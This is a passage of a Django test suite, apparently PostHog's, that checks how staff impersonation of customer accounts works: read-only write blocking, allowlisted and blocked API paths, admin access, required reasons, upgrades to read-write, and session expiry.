        self.user.save()

        # Use Django's standard Client instead of APIClient for these tests.
        # The loginas admin view expects form-encoded POST data, which is
        # Django Client's default (APIClient defaults to JSON).
        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def login_as_other_user(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false", "reason": "Test impersonation"},
            follow=True,
        )

    def login_as_other_user_read_only(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": "Test read-only impersonation"},
            follow=True,
        )

    def test_read_only_impersonation_blocks_write(self):
        """Verify read-only impersonation blocks DELETE requests with correct error."""
        dashboard = Dashboard.objects.create(team=self.team, name="Test Dashboard")

        self.login_as_other_user_read_only()

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        # Try to delete the dashboard
        response = self.client.delete(f"/api/projects/{self.team.id}/dashboards/{dashboard.id}/")

        assert response.status_code == 403
        response_data = response.json()
        assert response_data["type"] == "authentication_error"
        assert response_data["code"] == "impersonation_read_only"
        assert "read-only" in response_data["detail"].lower()

        # Verify dashboard still exists
        dashboard.refresh_from_db()
        assert dashboard.name == "Test Dashboard"

    def test_read_only_impersonation_allows_get_requests(self):
        """Verify read-only impersonation allows GET requests."""
        self.login_as_other_user_read_only()

        # Verify we're logged in as the other user
        response = self.client.get("/api/users/@me")
        assert response.status_code == 200
        assert response.json()["email"] == "other-user@posthog.com"

        # GET request to dashboards should work
        response = self.client.get(f"/api/projects/{self.team.id}/dashboards/")
        assert response.status_code == 200

    def test_reimpersonating_same_user_read_write_clears_read_only(self):
        self.login_as_other_user_read_only()
        assert self.client.get("/api/users/@me/").json()["is_impersonated_read_only"] is True

        # Re-impersonating the same user reuses the session (Django only flushes on a user change),
        # so the start must clear the prior read-only flag instead of silently forcing read-only.
        self.login_as_other_user()
        assert self.client.get("/api/users/@me/").json()["is_impersonated_read_only"] is False

    @parameterized.expand(
        [
            ("html_read_only", True, False, ""),
            ("json_read_only", True, True, ""),
            ("json_read_write", False, True, ""),
            ("json_opted_out", False, True, "Retry with read-only access"),
        ]
    )
    def test_rejected_reimpersonation_preserves_mode_and_reason(self, _name, read_only, json_response, reason):
        if read_only:
            self.login_as_other_user_read_only()
        else:
            self.login_as_other_user()

        if reason:
            self.other_user.allow_impersonation = False
            self.other_user.save(update_fields=["allow_impersonation"])

        response = self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false" if read_only else "true", "reason": reason},
            HTTP_ACCEPT="application/json" if json_response else "text/html",
            HTTP_REFERER="/some/page",
        )

        if json_response:
            assert response.status_code == 403
            assert response.json() == {"success": False}
        else:
            assert response.status_code == 302
            assert response.headers["Location"] == "/some/page"

        user = self.client.get("/api/users/@me/").json()
        assert user["id"] == self.other_user.id
        assert user["is_impersonated"] is True
        assert user["is_impersonated_read_only"] is read_only
        assert user["is_impersonated_reason"] == ("Test read-only impersonation" if read_only else "Test impersonation")

    @parameterized.expand(
        [
            ("query", "query/", {"query": {"kind": "EventsQuery", "select": ["event"]}}),
            ("query_kind", "query/HogQLQuery/", {"query": {"kind": "HogQLQuery", "query": "select 1"}}),
            # digit-containing kind — the allowlist regex used to miss these. The kind is
            # made up on purpose: the middleware matches on the path alone, and a real kind
            # here would execute a product-owned query runner from a core test.
            ("query_kind_digit", "query/SomeV2Query/", {"query": {"kind": "SomeV2Query"}}),
            ("query_upgrade", "query/upgrade/", {"query": {"kind": "EventsQuery", "select": ["event"]}}),
            ("endpoint_materialization_preview", "endpoints/some_endpoint/materialization_preview/", {}),
            (
                "external_data_schemas_incremental_fields",
                "external_data_schemas/00000000-0000-0000-0000-000000000000/incremental_fields/",
                {},
            ),
            (
                "warehouse_saved_queries_check_incremental",
                "warehouse_saved_queries/check_incremental/",
                {"query": "select 1"},
            ),
            (
                "exports",
                "exports/",
                {"export_format": "video/mp4", "export_context": {"session_recording_id": "test-session"}},
            ),
            ("hog_flows_user_blast_radius", "hog_flows/user_blast_radius/", {}),
            ("logs_query", "logs/query/", {}),
            # hyphenated action that the shorter `count` alternative must not shadow
            ("logs_count_ranges", "logs/count-ranges/", {"query": "not-a-dict"}),
            ("tracing_attribute_breakdown", "tracing/spans/attribute-breakdown/", {}),
            ("tracing_trace_by_id", "tracing/spans/trace/zzz/", {}),
            ("metrics_query", "metrics/query/", {}),
            ("experiments_setup_context", "experiments/setup_context/", {}),
            (
                "persons_properties_timeline",
                "persons/00000000-0000-0000-0000-000000000000/properties_timeline/",
                {},
            ),
        ]
    )
    def test_read_only_impersonation_allows_allowlisted_post(self, _name, path_suffix, body):
        self.login_as_other_user_read_only()

        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        response = self.client.post(
            f"/api/projects/{self.team.id}/{path_suffix}",
            data=body,
            content_type="application/json",
        )

        assert response.status_code != 403 or response.json().get("code") != "impersonation_read_only"

    @parameterized.expand(
        [
            ("logs_alerts", "logs/alerts/"),
            ("logs_views", "logs/views/"),
            ("logs_sampling_rules", "logs/sampling_rules/"),
            (
                "warehouse_saved_query_materialize",
                "warehouse_saved_queries/00000000-0000-0000-0000-000000000000/materialize/",
            ),
            ("experiments_create", "experiments/"),
            ("hog_flow_publish", "hog_flows/00000000-0000-0000-0000-000000000000/publish/"),
            ("hog_flow_bulk_delete", "hog_flows/bulk_delete/"),
        ]
    )
    def test_read_only_impersonation_blocks_mutating_siblings(self, _name, path_suffix):
        self.login_as_other_user_read_only()

        # Every allowlist entry names its action exactly, because each of these prefixes also
        # hosts mutating actions. Widening one to its prefix would reach these.
        response = self.client.post(
            f"/api/projects/{self.team.id}/{path_suffix}",
            data={},
            content_type="application/json",
        )

        assert response.status_code == 403
        assert response.json()["code"] == "impersonation_read_only"

    def test_read_only_impersonation_blocks_query_cancellation(self):
        self.login_as_other_user_read_only()

        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        # DELETE /query/<id>/ cancels a query. The ID below matches the allowlisted query
        # path pattern, so only the method check keeps this blocked.
        response = self.client.delete(f"/api/projects/{self.team.id}/query/SomeQueryId123/")

        assert response.status_code == 403
        assert response.json()["code"] == "impersonation_read_only"

    def test_regular_impersonation_allows_write(self):
        """Verify regular (non-read-only) impersonation can still write."""
        dashboard = Dashboard.objects.create(team=self.team, name="Test Dashboard")

        self.login_as_other_user()

        start = ActivityLog.objects.filter(scope="User", activity="logged_in", item_id=str(self.other_user.id)).latest(
            "created_at"
        )
        assert (
            start.user_id,
            start.was_impersonated,
            start.credential_type,
            start.credential_id,
            start.impersonated_by_id,
        ) == (self.user.id, True, "session", None, self.user.id)

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        # Update should work with regular impersonation
        response = self.client.patch(
            f"/api/projects/{self.team.id}/dashboards/{dashboard.id}/",
            data={"name": "Updated Dashboard"},
            content_type="application/json",
        )

        assert response.status_code == 200

        # Verify dashboard was updated
        dashboard.refresh_from_db()
        assert dashboard.name == "Updated Dashboard"

        log = ActivityLog.objects.filter(scope="Dashboard", item_id=str(dashboard.id)).latest("created_at")
        assert (log.user, log.was_impersonated, log.credential_type, log.impersonated_by_id) == (
            self.other_user,
            True,
            "session",
            self.user.id,
        )

    @parameterized.expand(
        [
            ("user_disallows", {"allow_impersonation": False}),
            ("service_account", {"type": UserType.SERVICE_ACCOUNT}),
        ]
    )
    def test_impersonation_blocked(self, _name: str, target_fields: dict[str, Any]) -> None:
        User.objects.filter(pk=self.other_user.pk).update(**target_fields)

        self.login_as_other_user()

        # Should still be logged in as original user
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email

    def test_read_only_impersonation_blocked_when_user_disallows(self):
        """Verify read-only impersonation fails when target user has allow_impersonation=False."""
        self.other_user.allow_impersonation = False
        self.other_user.save()

        self.login_as_other_user_read_only()

        # Should still be logged in as original user
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email

    @parameterized.expand([("with_trailing_slash", "/logout/"), ("without_trailing_slash", "/logout")])
    def test_read_only_impersonation_logout_redirects_to_user_admin(self, _name, logout_path):
        self.login_as_other_user_read_only()

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        # Explicit logout via main logout endpoint — frontend submits to /logout (no slash),
        # while server-side tooling and tests sometimes use /logout/. Both must work.
        response = self.client.post(logout_path)

        assert response.status_code == 302
        assert response.headers["Location"] == f"/admin/posthog/user/{self.other_user.id}/change/"

        # Verify we're back to original user
        assert self.client.get("/api/users/@me").json()["email"] == self.user.email

    def test_read_only_impersonation_allows_set_current_organization(self):
        """Verify read-only impersonation allows PATCH with only set_current_organization."""
        self.login_as_other_user_read_only()

        response = self.client.patch(
            "/api/users/@me/",
            data={"set_current_organization": str(self.organization.id)},
            content_type="application/json",
        )

        assert response.status_code == 200

    def test_read_only_impersonation_blocks_set_current_organization_with_other_fields(
        self,
    ):
        """Verify read-only impersonation blocks PATCH with set_current_organization plus other fields."""
        self.login_as_other_user_read_only()

        response = self.client.patch(
            "/api/users/@me/",
            data={
                "set_current_organization": str(self.organization.id),
                "first_name": "Hacked",
            },
            content_type="application/json",
        )

        assert response.status_code == 403
        assert response.json()["code"] == "impersonation_read_only"


@override_settings(IMPERSONATION_TIMEOUT_SECONDS=100)
@override_settings(IMPERSONATION_IDLE_TIMEOUT_SECONDS=20)
@override_settings(ADMIN_PORTAL_ENABLED=True)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_KEY=None)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_SECRET=None)
# Bypass ManifestStaticFilesStorage so admin templates render in tests without a manifest.
@override_settings(STORAGES={"staticfiles": {"BACKEND": "django.contrib.staticfiles.storage.StaticFilesStorage"}})
class TestAdminImpersonationMiddleware(APIBaseTest):
    """Tests AdminImpersonationMiddleware: admin panel must remain accessible to the
    original staff user during impersonation, even though `request.user` would
    normally be the (non-staff) impersonated customer."""

    other_user: User

    def setUp(self):
        super().setUp()
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )
        self.user.is_staff = True
        self.user.save()

        # Use Django's standard Client because the loginas admin view expects
        # form-encoded POST data (APIClient defaults to JSON).
        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def login_as_other_user(self):
        # Don't `follow=True` — the post-loginas redirect lands on `/` which renders
        # the frontend's index.html (not present in tests).
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false", "reason": "Test impersonation"},
        )

    def test_admin_index_accessible_during_impersonation(self):
        """The admin index must respond 200, not redirect to /admin/login/, during impersonation."""
        self.login_as_other_user()

        # API confirms we're impersonating
        assert self.client.get("/api/users/@me").json()["email"] == "other-user@posthog.com"

        response = self.client.get("/admin/")
        assert response.status_code == 200
        # Banner should be rendered with the impersonated user
        assert b"other-user@posthog.com" in response.content

    def test_admin_index_redirects_when_no_impersonation_and_not_staff(self):
        """Sanity check: a non-staff user without impersonation still cannot access /admin/."""
        self.user.is_staff = False
        self.user.save()

        response = self.client.get("/admin/")
        # Django redirects to /admin/login/ for unauthorized requests
        assert response.status_code == 302
        assert "/admin/login" in response.headers.get("Location", "")

    def test_non_admin_paths_still_use_impersonated_user(self):
        """Outside of /admin/, the impersonated user must remain in effect."""
        self.login_as_other_user()

        response = self.client.get("/api/users/@me/")
        assert response.status_code == 200
        assert response.json()["email"] == "other-user@posthog.com"

    def test_admin_logout_still_sees_impersonated_user(self):
        """/admin/logout/ must keep the impersonated user as request.user so it can
        redirect back to that user's admin change page."""
        self.login_as_other_user()

        response = self.client.get("/admin/logout/")
        assert response.status_code == 302
        assert response.headers["Location"] == f"/admin/posthog/user/{self.other_user.id}/change/"

    def test_admin_unaffected_when_not_impersonating(self):
        """Regular staff users without an impersonation session still access admin normally."""
        response = self.client.get("/admin/")
        assert response.status_code == 200

    def login_as_other_user_read_only(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": "Test read-only impersonation"},
        )

    def test_api_writes_still_blocked_during_read_only_impersonation(self):
        """Non-admin write requests must still be blocked under read-only impersonation."""
        from products.dashboards.backend.models.dashboard import Dashboard

        dashboard = Dashboard.objects.create(team=self.team, name="Test Dashboard")
        self.login_as_other_user_read_only()

        response = self.client.delete(f"/api/projects/{self.team.id}/dashboards/{dashboard.id}/")
        assert response.status_code == 403
        assert response.json()["code"] == "impersonation_read_only"

    @parameterized.expand(
        [
            ("loses_staff", {"is_staff": False}),
            ("deactivated", {"is_active": False}),
            ("not_human", {"type": UserType.SERVICE_ACCOUNT}),
        ]
    )
    def test_admin_blocked_when_original_user_cannot_swap(self, _name, user_attrs):
        """The swap requires `original_user.is_active and original_user.is_staff`.
        Falsifying either attribute on the original user must block admin access on
        the next request — proves both halves of the gate are load-bearing."""
        self.login_as_other_user()
        for attr, val in user_attrs.items():
            setattr(self.user, attr, val)
        self.user.save()

        response = self.client.get("/admin/")
        assert response.status_code == 302
        assert "/admin/login" in response.headers.get("Location", "")

    def test_admin_index_banner_shows_both_staff_and_customer_email(self):
        """The banner must surface both identities. The existing test only asserts the
        customer email — a regression dropping the staff portion would pass it. This test
        pins both halves; it also proves request.user is swapped at template render time."""
        self.login_as_other_user()
        response = self.client.get("/admin/")
        assert response.status_code == 200
        assert self.other_user.email.encode() in response.content, "impersonated customer email missing from banner"
        assert self.user.email.encode() in response.content, (
            "staff user email missing from banner — request.user not swapped at template render"
        )

    def test_swap_rejects_tampered_session_flag(self):
        """`get_original_user_from_session` unsigns `la_settings.USER_SESSION_FLAG` via
        `TimestampSigner`. A session value lacking a valid signature must not produce a
        swap, even when `is_impersonated_session(request)` returns True. Pins the
        cryptographic boundary."""
        self.login_as_other_user()

        # Inject the STAFF user's PK as an unsigned value. If signature verification
        # were bypassed, `get_original_user_from_session` would return the staff user,
        # both `is_active` and `is_staff` would be True, the swap would succeed, and
        # `/admin/` would return 200 (not 302). The 302 assertion therefore directly
        # pins the TimestampSigner gate — a bypass would change the response.
        session = self.client.session
        session[la_settings.USER_SESSION_FLAG] = str(self.user.pk)
        session.save()

        response = self.client.get("/admin/")
        assert response.status_code == 302
        assert "/admin/login" in response.headers.get("Location", "")

    def test_swap_no_ops_when_original_user_deleted(self):
        """If the original user has been deleted between session start and the current
        request, `User.objects.get(pk=...)` raises DoesNotExist; the helper catches it
        and returns None. Middleware must leave request.user untouched."""
        self.login_as_other_user()
        impersonated_pk = self.other_user.pk

        self.user.delete()

        response = self.client.get("/admin/")
        assert response.status_code == 302
        assert "/admin/login" in response.headers.get("Location", "")
        assert User.objects.filter(pk=impersonated_pk).exists()

    def test_read_only_bypass_does_not_fire_for_path_without_trailing_slash(self):
        """`request.path.startswith('/admin/')` requires the trailing slash. A bare
        `/admin` POST must NOT bypass the read-only middleware. Asserts the prefix
        check correctly excludes the trailing-slash-less form — boundary test against
        future tweaks to the prefix check."""
        self.login_as_other_user_read_only()

        response = self.client.post("/admin", data={})
        # The read-only middleware must block this POST since `/admin` does NOT
        # match the `/admin/` prefix. The bypass branch is gated on the same
        # `startswith('/admin/')` check that the AdminImpersonationMiddleware uses,
        # so blocking here proves both checks correctly exclude this path.
        assert response.status_code == 403, (
            f"expected 403 (read-only block), got {response.status_code}: {response.content[:200]!r}"
        )
        assert response.json().get("code") == "impersonation_read_only", (
            f"expected impersonation_read_only response, got: {response.content!r}"
        )


@override_settings(IMPERSONATION_TIMEOUT_SECONDS=100)
@override_settings(IMPERSONATION_IDLE_TIMEOUT_SECONDS=20)
@override_settings(ADMIN_PORTAL_ENABLED=True)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_KEY=None)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_SECRET=None)
class TestImpersonationBlockedPathsMiddleware(APIBaseTest):
    other_user: User

    def setUp(self):
        super().setUp()
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )
        self.user.is_staff = True
        self.user.save()

        # Use Django's standard Client instead of APIClient for these tests.
        # The loginas admin view expects form-encoded POST data, which is
        # Django Client's default (APIClient defaults to JSON).
        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def login_as_other_user(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false", "reason": "Test impersonation"},
            follow=True,
        )

    def test_impersonation_allows_get_to_users_api(self):
        """Verify impersonation allows GET requests to /api/users/."""
        self.login_as_other_user()

        response = self.client.get("/api/users/@me/")
        assert response.status_code == 200
        assert response.json()["email"] == "other-user@posthog.com"

    def test_impersonation_blocks_patch_to_users_api(self):
        """Verify any impersonation blocks PATCH requests to /api/users/."""
        self.login_as_other_user()

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        # Try to update user
        response = self.client.patch(
            "/api/users/@me/",
            data={"first_name": "Changed"},
            content_type="application/json",
        )

        assert response.status_code == 403
        response_data = response.json()
        assert response_data["type"] == "authentication_error"
        assert response_data["code"] == "impersonation_path_blocked"

    def test_non_impersonated_session_can_patch_users_api(self):
        """Verify non-impersonated sessions can PATCH /api/users/."""
        response = self.client.patch(
            "/api/users/@me/",
            data={"first_name": "Updated"},
            content_type="application/json",
        )

        assert response.status_code == 200
        self.user.refresh_from_db()
        assert self.user.first_name == "Updated"

    def test_impersonation_allows_set_current_organization(self):
        """Verify impersonation allows PATCH with only set_current_organization."""
        self.login_as_other_user()

        response = self.client.patch(
            "/api/users/@me/",
            data={"set_current_organization": str(self.organization.id)},
            content_type="application/json",
        )

        assert response.status_code == 200

    def test_impersonation_blocks_set_current_organization_with_other_fields(self):
        """Verify impersonation blocks PATCH with set_current_organization plus other fields."""
        self.login_as_other_user()

        response = self.client.patch(
            "/api/users/@me/",
            data={
                "set_current_organization": str(self.organization.id),
                "first_name": "Hacked",
            },
            content_type="application/json",
        )

        assert response.status_code == 403
        assert response.json()["code"] == "impersonation_path_blocked"

    def test_impersonation_allows_get_to_personal_api_keys(self):
        """Verify impersonation allows GET requests to /api/personal_api_keys/."""
        self.login_as_other_user()

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        response = self.client.get("/api/personal_api_keys/")
        assert response.status_code == 200

    def test_impersonation_blocks_post_to_personal_api_keys(self):
        """Verify any impersonation blocks POST requests to /api/personal_api_keys/."""
        self.login_as_other_user()

        # Verify we're logged in as the other user
        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        response = self.client.post(
            "/api/personal_api_keys/",
            data={"label": "Test Key"},
            content_type="application/json",
        )

        assert response.status_code == 403
        response_data = response.json()
        assert response_data["type"] == "authentication_error"
        assert response_data["code"] == "impersonation_path_blocked"

    @parameterized.expand(
        [
            ("no_trailing_slash", "/api/personal_api_keys"),
            ("format_suffix", "/api/personal_api_keys.json"),
            ("format_suffix_with_slash", "/api/personal_api_keys.json/"),
        ]
    )
    def test_impersonation_blocks_post_to_personal_api_keys_path_variants(self, _name: str, path: str):
        """The DefaultRouterPlusPlus router accepts an optional trailing slash and a DRF format
        suffix, so each of these paths reaches the same viewset as /api/personal_api_keys/.
        A startswith check against "/api/personal_api_keys/" alone is bypassed by all of them."""
        self.login_as_other_user()

        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        response = self.client.post(
            path,
            data={"label": "Test Key"},
            content_type="application/json",
        )

        assert response.status_code == 403, (
            f"expected 403 (impersonation block), got {response.status_code}: {response.content[:200]!r}"
        )
        response_data = response.json()
        assert response_data["type"] == "authentication_error"
        assert response_data["code"] == "impersonation_path_blocked"

    def test_impersonation_blocks_patch_to_users_api_without_trailing_slash(self):
        """Same bypass class as the personal_api_keys slashless test: /api/users/@me
        (no trailing slash) must be blocked just like /api/users/@me/."""
        self.login_as_other_user()

        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        response = self.client.patch(
            "/api/users/@me",
            data={"first_name": "Changed"},
            content_type="application/json",
        )

        assert response.status_code == 403, (
            f"expected 403 (impersonation block), got {response.status_code}: {response.content[:200]!r}"
        )
        assert response.json()["code"] == "impersonation_path_blocked"

    @parameterized.expand(
        [
            ("register_begin", "/api/webauthn/register/begin/", "/api/webauthn/register/", ""),
            ("register_complete", "/api/webauthn/register/complete/", "/api/webauthn/register/", ""),
            ("credential_verify", "/api/webauthn/credentials/1/verify/", "/api/webauthn/credentials/", ""),
            ("register_under_mount_prefix", "/api/webauthn/register/begin/", "/api/webauthn/register/", "/posthog"),
            ("social_disconnect", "/disconnect/github/", "/disconnect/", ""),
        ]
    )
    def test_impersonation_blocks_sign_in_method_changes(
        self, _name: str, path: str, blocked_path: str, script_name: str
    ):
        self.login_as_other_user()

        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

        metrics_client = MagicMock()
        with patch("posthog.helpers.impersonation.posthoganalytics.default_client", metrics_client):
            response = self.client.post(path, data={}, content_type="application/json", SCRIPT_NAME=script_name)

        assert response.status_code == 403, (
            f"expected 403 (impersonation block), got {response.status_code}: {response.content[:200]!r}"
        )
        assert response.json()["code"] == "impersonation_path_blocked"
        metrics_client.metrics.count.assert_called_once_with(
            IMPERSONATION_BLOCKED_METRIC, 1, attributes={"target": blocked_path}
        )


@override_settings(ADMIN_PORTAL_ENABLED=True)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_KEY=None)
@override_settings(ADMIN_AUTH_GOOGLE_OAUTH2_SECRET=None)
class TestImpersonationLoginReasonRequired(APIBaseTest):
    other_user: User

    def setUp(self):
        super().setUp()
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )
        self.user.is_staff = True
        self.user.save()

        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def test_impersonation_rejected_without_reason(self):
        """Verify impersonation is rejected when no reason is provided."""
        self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true"},
            follow=True,
        )

        # Should still be logged in as original staff user (impersonation rejected)
        assert self.client.get("/api/users/@me/").json()["email"] == self.user.email

    @parameterized.expand([("html", False), ("json", True)])
    def test_impersonation_succeeds_with_reason(self, _name, json_response):
        """Verify impersonation succeeds when a reason is provided."""
        self.client = cast(Any, DjangoClient(enforce_csrf_checks=True))
        self.client.force_login(self.user)
        csrf_token = "a" * 32
        self.client.cookies[settings.CSRF_COOKIE_NAME] = csrf_token

        response = self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": "Investigating support ticket #1234"},
            HTTP_ACCEPT="application/json" if json_response else "text/html",
            HTTP_X_CSRFTOKEN=csrf_token,
        )
        assert response.status_code == (200 if json_response else 302)
        if json_response:
            assert response.json() == {"success": True}
        assert response.cookies[settings.CSRF_COOKIE_NAME].value != csrf_token
        assert "Cookie" in response.headers["Vary"]

        # Should now be logged in as other user
        assert self.client.get("/api/users/@me/").json()["email"] == "other-user@posthog.com"

    def test_impersonation_rejected_with_empty_reason(self):
        """Verify impersonation is rejected when reason is empty string."""
        self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": ""},
            follow=True,
        )

        # Should still be logged in as original staff user
        assert self.client.get("/api/users/@me/").json()["email"] == self.user.email

    def test_impersonation_rejected_with_whitespace_only_reason(self):
        """Verify impersonation is rejected when reason is only whitespace."""
        self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": "   "},
            follow=True,
        )

        # Should still be logged in as original staff user
        assert self.client.get("/api/users/@me/").json()["email"] == self.user.email


class TestUpgradeImpersonation(APIBaseTest):
    other_user: User

    def setUp(self):
        super().setUp()
        self.other_user = User.objects.create_and_join(
            self.organization, email="other-user@posthog.com", password="123456"
        )
        self.user.is_staff = True
        self.user.save()

        self.client = cast(Any, DjangoClient())
        self.client.force_login(self.user)

    def login_as_read_only(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "true", "reason": "Initial read-only impersonation"},
            follow=True,
        )

    def login_as_read_write(self):
        return self.client.post(
            reverse("loginas-user-login", kwargs={"user_id": self.other_user.id}),
            data={"read_only": "false", "reason": "Initial read-write impersonation"},
            follow=True,
        )

    @patch("posthoganalytics.capture")
    def test_upgrade_succeeds_from_read_only_with_reason(self, mock_capture):
        self.login_as_read_only()

        # Verify we're in read-only mode
        user_response = self.client.get("/api/users/@me/")
        assert user_response.json()["is_impersonated_read_only"] is True

        # Upgrade to read-write
        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "Need to make changes for support ticket #5678"}),
            content_type="application/json",
        )
        assert response.status_code == 200
        assert response.json()["success"] is True

        # Verify we're now in read-write mode
        user_response = self.client.get("/api/users/@me/")
        assert user_response.json()["is_impersonated_read_only"] is False

        session_key = self.client.session.session_key
        assert session_key
        events = {
            call.kwargs["event"]: call.kwargs["properties"]
            for call in mock_capture.call_args_list
            if call.kwargs.get("event") in ("impersonation_started", "impersonation_upgraded")
        }
        for event in ("impersonation_started", "impersonation_upgraded"):
            assert str(events[event]["target_user_id"]) == str(self.other_user.id)
            assert events[event]["$ip"] == "127.0.0.1"
            assert events[event]["session_public_id"] == str(session_public_id(session_key))

    def test_start_exposes_reason_on_user_api(self):
        self.login_as_read_only()
        assert self.client.get("/api/users/@me/").json()["is_impersonated_reason"] == "Initial read-only impersonation"

    def test_upgrade_returns_404_when_not_impersonated(self):
        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "Some reason"}),
            content_type="application/json",
        )
        assert response.status_code == 404

    def test_upgrade_returns_404_when_already_read_write(self):
        self.login_as_read_write()

        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "Some reason"}),
            content_type="application/json",
        )
        assert response.status_code == 404

    def test_upgrade_returns_400_without_reason(self):
        self.login_as_read_only()

        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({}),
            content_type="application/json",
        )
        assert response.status_code == 400
        assert "reason" in response.json()["error"].lower()

    def test_upgrade_returns_400_with_empty_reason(self):
        self.login_as_read_only()

        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "   "}),
            content_type="application/json",
        )
        assert response.status_code == 400

    @patch("ee.admin.loginas_views.get_original_user_from_session", return_value=None)
    def test_upgrade_returns_400_when_staff_user_not_found(self, mock_get_staff):
        self.login_as_read_only()

        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "Some reason"}),
            content_type="application/json",
        )
        assert response.status_code == 400
        assert response.json()["error"] == "Unable to upgrade impersonation"

    def test_upgrade_returns_400_when_staff_demoted_mid_session(self):
        self.login_as_read_only()

        # Revoke staff privileges mid-session
        self.user.is_staff = False
        self.user.save()

        response = self.client.post(
            reverse("impersonation-upgrade"),
            data=json.dumps({"reason": "Some reason"}),
            content_type="application/json",
        )
        assert response.status_code == 400
        assert response.json()["error"] == "Unable to upgrade impersonation"


@override_settings(SESSION_COOKIE_AGE=100)
class TestSessionAgeMiddleware(APIBaseTest):
    def setUp(self):
        super().setUp()
        cache.clear()
        # Patch time.time before login to ensure session creation time is correct
        self.time_patcher = patch("time.time", return_value=1704110400.0)  # 2024-01-01 12:00:00
        self.time_patcher.start()
        self.client.force_login(self.user)
        self.time_patcher.stop()

    def tearDown(self):
        super().tearDown()
        cache.clear()
        # Ensure any remaining patches are stopped
        self.time_patcher.stop()

    @time_machine.travel("2024-01-01 12:00:00", tick=False)
    @patch("time.time", return_value=1704110400.0)  # 2024-01-01 12:00:00
    def test_session_continues_when_not_expired(self, mock_time):
        # Initial request sets session creation time
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            self.client.session.get(settings.SESSION_COOKIE_CREATED_AT_KEY),
            1704110400.0,
        )

        # Move forward 99 seconds (before timeout)
        mock_time.return_value = 1704110499.0  # 2024-01-01 12:01:39
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)

    @parameterized.expand(
        [
            ("app_root", "get", "/", ""),
            (
                "page_with_query",
                "get",
                "/project/2/dashboard/5?date_from=-7d&tab=a",
                "&next=/project/2/dashboard/5%3Fdate_from%3D-7d%26tab%3Da",
            ),
            ("share_link", "get", "/shared/share-token", "&next=/shared/share-token"),
            ("login_token_link", "get", "/agentic/login?token=one-time-token&team_id=2", ""),
            ("oauth_callback", "get", "/toolbar_oauth/callback?code=one-time-code&state=signed-state", ""),
            ("api_key_in_query", "get", "/api/projects/?Personal_API_Key=not-a-real-key", ""),
            ("form_post", "post", "/project/2/dashboard/5", ""),
        ]
    )
    @time_machine.travel("2024-01-01 12:00:00", tick=False)
    @patch("time.time", return_value=1704110400.0)  # 2024-01-01 12:00:00
    def test_session_expires_after_total_time(self, _name, method, path, expected_next, mock_time):
        # Initial request sets session creation time
        response = self.client.get("/")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            self.client.session.get(settings.SESSION_COOKIE_CREATED_AT_KEY),
            1704110400.0,
        )

        # Move forward past total session age (101 seconds)
        mock_time.return_value = 1704110501.0  # 2024-01-01 12:01:41
        response = getattr(self.client, method)(path)
        # Should redirect to login
        self.assertEqual(response.status_code, 302)
        self.assertEqual(
            response.headers["Location"],
            "/login?message=Your%20session%20has%20expired.%20Please%20log%20in%20again." + expected_next,
        )

    @time_machine.travel("2024-01-01 12:00:00", tick=False)
    @patch("time.time", return_value=1704110400.0)  # 2024-01-01 12:00:00
